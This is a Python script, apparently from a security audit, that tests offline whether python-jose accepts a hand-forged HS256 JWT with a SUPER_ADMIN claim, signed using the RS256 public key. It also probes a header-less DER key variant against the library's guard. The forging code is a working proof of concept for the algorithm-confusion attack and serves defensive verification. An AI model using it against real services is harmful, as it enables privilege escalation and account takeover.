"""F2 verification — SAFE, fully OFFLINE test.

Question: does python-jose's jwt.decode() accept an HS256 token whose HMAC
secret is the RS256 *public* key, when decode allows algorithms=["RS256",
"HS256"]?

This mirrors the exact pattern in app/services/auth_service.py:decode_token():
    jwt.decode(token, settings.jwt_public_key, algorithms=["RS256", "HS256"])

The forged token is hand-crafted with the Python stdlib (hmac/hashlib/base64)
— exactly what a real attacker would do. python-jose is used ONLY on the
verification side, matching the server. Public-key knowledge is the only
attacker input (public keys are public by definition).

Safety:
- No database, no network, no filesystem writes, no app imports.
- Generates a THROWAWAY RSA keypair in memory (never touches the real one).

Exit code: 0 = vulnerability CONFIRMED, 1 = refuted / jose blocks it.
"""

import base64
import hashlib
import hmac
import importlib.metadata
import json
import sys
import time

from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from jose import jwt

print(f"python-jose version: {importlib.metadata.version('python-jose')}")

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

# ── 1. Throwaway RSA keypair (attacker only ever sees the public half) ──
key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
private_pem = key.private_bytes(
    serialization.Encoding.PEM,
    serialization.PrivateFormat.PKCS8,
    serialization.NoEncryption(),
).decode()
public_pem = key.public_key().public_bytes(
    serialization.Encoding.PEM,
    serialization.PublicFormat.SubjectPublicKeyInfo,
).decode()

# ── 2. Forge an HS256 token by hand — secret = the RS256 PUBLIC key PEM ──
header = {"alg": "HS256", "typ": "JWT"}
claims = {
    "sub": "victim-user-id",
    "role": "SUPER_ADMIN",
    "type": "access",
    "exp": int(time.time()) + 1800,
}
signing_input = (
    b64url(json.dumps(header, separators=(",", ":")).encode())
    + "."
    + b64url(json.dumps(claims, separators=(",", ":")).encode())
)
forged_sig = b64url(
    hmac.new(public_pem.encode(), signing_input.encode(), hashlib.sha256).digest()
)
forged_token = f"{signing_input}.{forged_sig}"

# ── 3. Decode exactly like auth_service.decode_token() (RS256 branch) ──
def decode_token_like_auth_service(token: str):
    """Mirror of auth_service.decode_token() when jwt_public_key is configured."""
    try:
        return jwt.decode(token, public_pem, algorithms=["RS256", "HS256"])
    except Exception as e:
        return {"__error__": f"{type(e).__name__}: {e}"}

result = decode_token_like_auth_service(forged_token)
print("\nHand-forged HS256 token (secret = RS256 public PEM) accepted?", end=" ")
if "__error__" in result:
    print("NO — rejected by decode")
    print("  Reason:", result["__error__"])
    print("\nF2 REFUTED for this configuration: python-jose refuses to use the")
    print("public-key PEM as an HMAC secret (substring guard in HMACKey).")
else:
    print("YES — decoded claims:", {k: v for k, v in result.items() if k != "exp"})
    print("\nF2 CONFIRMED: an attacker with only the PUBLIC key can mint valid")
    print("SUPER_ADMIN access tokens while the server runs in RS256 mode.")
    sys.exit(0)

# ── 4. Sanity controls (prove the harness itself is sound) ──
legit = jwt.encode(claims, private_pem, algorithm="RS256")
legit_result = decode_token_like_auth_service(legit)
assert "__error__" not in legit_result, "control failed: legit RS256 token rejected?!"

tampered = legit[:-3] + ("AAA" if legit[-3:] != "AAA" else "BBB")
tampered_result = decode_token_like_auth_service(tampered)
assert "__error__" in tampered_result, "control failed: tampered RS256 accepted?!"
assert "JWKError" not in tampered_result, (
    "control failed: tampered RS256 hit the key guard instead of a signature error"
)

assert "JWKError" in result["__error__"], (
    "expected the asymmetric-key guard, got a different rejection: "
    + result["__error__"]
)
print("Controls: legit RS256 accepted [OK], tampered RS256 rejected [OK],")
print("          rejection reason is the HMAC/asymmetric-key guard [OK]")

# ── 5. Secondary probe: DER-only (header-less) public key representation ──
# The 3.3.0 guard is a substring blacklist; a jwt_public_key stored WITHOUT
# PEM headers (raw base64 DER) would NOT match it. Test whether the confusion
# then succeeds end-to-end (attacker signs with the same string as HMAC).
der_b64 = base64.b64encode(
    key.public_key().public_bytes(
        serialization.Encoding.DER,
        serialization.PublicFormat.SubjectPublicKeyInfo,
    )
).decode()
forged_sig_der = b64url(
    hmac.new(der_b64.encode(), signing_input.encode(), hashlib.sha256).digest()
)
forged_token_der = f"{signing_input}.{forged_sig_der}"
try:
    r = jwt.decode(forged_token_der, der_b64, algorithms=["RS256", "HS256"])
    print("\nDER-encoded (no PEM header) public key: HS256 confusion ACCEPTED --")
    print("the substring guard does not cover header-less key formats.")
except Exception as e:
    print("\nDER-encoded (no PEM header) public key: rejected —", f"{type(e).__name__}: {e}")

sys.exit(1)
